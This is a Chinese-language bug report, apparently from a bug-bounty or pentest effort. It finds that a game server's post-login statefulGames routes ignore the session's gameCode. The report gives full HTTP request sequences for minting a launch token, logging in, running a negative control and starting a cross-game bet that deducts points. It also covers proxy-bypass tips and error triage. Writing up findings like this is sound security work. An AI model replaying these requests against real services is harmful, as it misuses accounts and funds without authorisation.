# RGS statefulGames 后置路由不校验会话 gameCode

## 结论一句话
`/platforms/{platformCode}/login` 把启动令牌的 gameCode 写进 sessionToken 并强制 token.gameCode == body.gameCode；
但登录后的 `/games/statefulGames/{info,start,action}` 不比对会话 gameCode 与请求体 gameCode，
因此持 A 游戏令牌的会话可以查询并真实开局 B 游戏（同 platformCode、同币种下）。

影响分级：**low / 设计缺陷**。platformCode 租户隔离仍生效（跨租户 401），账户按平台+币种归属，
同平台内这些游戏玩家本就可用同一账号合法启动，未构成跨游戏/跨币种权益绕过。
价值点：更正"登录层绑定了 gameCode ⇒ 后置接口也绑定"的假设。

## 拓扑
- Scion 玩家后端：`https://api.<env>.rubyscion.tech`（自助注册，Firebase/email 登录，签发玩家 Bearer）
- RGS 游戏服务：`https://api.<env>.rgs.rubygames.tech`（`/platforms/{platformCode}/...`）
- 游戏前端不走：会改写/代理请求，必须直连 RGS API。

## 前置
1. 自建玩家 + Scion 玩家 sessionToken（authMethod=firebase）。
2. 直连：`python3 requests(trust_env=False)` 或 `curl --noproxy '*'`；本机有系统代理时不这样做会 403 或落到别的边缘。
3. 目标 platformCode（实测 `peakplay`）已开通至少两款 stateful 游戏。

## 复现（逐发，含阴性对照）

### S1 铸启动令牌（gameCode 来自 launchconfig 的 gameId）
```http
POST https://api.<env>.rubyscion.tech/player/games/lootwinner/launchconfig
Authorization: Bearer <scion sessionToken>
Content-Type: application/json

{"gameId":"aces-high","currency":"SWEEPS_COINS"}
```
→ `200 {"gameUrl":"https://.../launcher.html?...&currency=SWEEP_TICKETS...#token=eyJ..."}`
解 JWT payload：`{"currency":"SC","gameCode":"aces-high","uid":"<uuid>"}`

### S2 登录换 RGS 会话
```http
POST https://api.<env>.rgs.rubygames.tech/platforms/<platformCode>/login
Content-Type: application/json

{"token":"<S1 的 launch token>","currency":"SWEEP_TICKETS","gameCode":"aces-high"}
```
→ `200 {"userId":"<uuid>","accounts":[{"balance":0,"currency":"SWEEP_TICKETS"}],"sessionToken":"eyJ..."}`
sessionToken payload：`{"platformCode":"<platformCode>","currency":"SWEEP_TICKETS","gameCode":"aces-high"}`

### S3 阴性对照（证明登录层确实校验 gameCode）
同一个 launch token，body 改成别的游戏：
```http
POST https://api.<env>.rgs.rubygames.tech/platforms/<platformCode>/login
{"token":"<同一个 launch token>","currency":"SWEEP_TICKETS","gameCode":"paddys-cauldron-chaos"}
```
→ `400 {"error":{"message":"cannot login user"}}`

### S4 跨 gameCode 调 info
```http
POST https://api.<env>.rgs.rubygames.tech/platforms/<platformCode>/games/statefulGames/info
Authorization: Bearer <S2 的 sessionToken（gameCode=aces-high）>
Content-Type: application/json

{"gameCode":"keno"}
```
→ `200 {"info":{"numbersTotal":80,...},"pendingGames":[]}`
对 `paddys-cauldron-chaos / tile-tapper / ramblin-roulette / cyber-night-dice / bingo` 同法均 200。

### S5 真正开局并扣款（最强判据）
```http
POST https://api.<env>.rgs.rubygames.tech/platforms/<platformCode>/games/statefulGames/start
Authorization: Bearer <S2 的 sessionToken（gameCode=aces-high）>
Content-Type: application/json

{"gameCode":"paddys-cauldron-chaos","config":"easy","bets":[{"betAmount":10,"currency":"POINTS"}]}
```
→ `200 {"accounts":[{"balance":8716,"currency":"POINTS"}],"bets":[{"betId":"01a1c13b-...","userId":"01a1c00d-..."}],"gameId":"<uuidv7>"}`
实测下注前余额 8726，下注后 8716 → 真实扣 10 POINTS，不是空壳 200。

## 判据汇总
| 观察 | 含义 |
|---|---|
| S3 = 400 cannot login user | 登录层强制 gameCode 一致（排除了"登录根本不校验"） |
| S4/S5 用 gameCode=aces-high 的会话打别的 gameCode = 200 且真实扣款 | 后置路由不校验会话 gameCode，结论成立 |
| 跨 platformCode 调用 = 401 | 租户隔离生效，影响面被限制在单 platformCode 内 |

## 失败原因对照（避免误判）
- **401**：platformCode/租户不对，或 token 过期 → 这是隔离生效，不是漏洞。
- **404 / unknown gameCode**：该 platformCode 未开通这款游戏。
- **400 `Failed to start stateful game: Start new game failed - Failed to make withdrawal for transaction: ...`**：schema 已过，卡在提款/币种/provisioning，**不是** gameCode 被拒。实测其余 5 款即此状态（余额不变），说明限制在 currency/provisioning 而非 gameCode。
- **先报 schema 400**：config 形状不对。用该游戏 game bundle 里的正确形状——tile-tapper `"regular"`、keno/bingo/roulette/dice `[{"inputs":[...]}]`（bingo 可省略 config）。
- **403 / 落到奇怪页面**：走了系统代理，改 `--noproxy '*'` 或 `trust_env=False`。

## 影响面
可利用路径仅限"同 platformCode + 同币种 + 该平台已开通的 stateful 游戏"，而这些游戏对玩家本就开放合法启动，
所以不产生额外权益、不跨币种、不跨租户 → 低危设计缺陷而非高危越权。
下游价值：任何 RGS 类目标都不要把会话里的 gameCode 当权限边界；要对一款游戏做访问控制，必须在每个后置接口或 provisioning 层再校验。
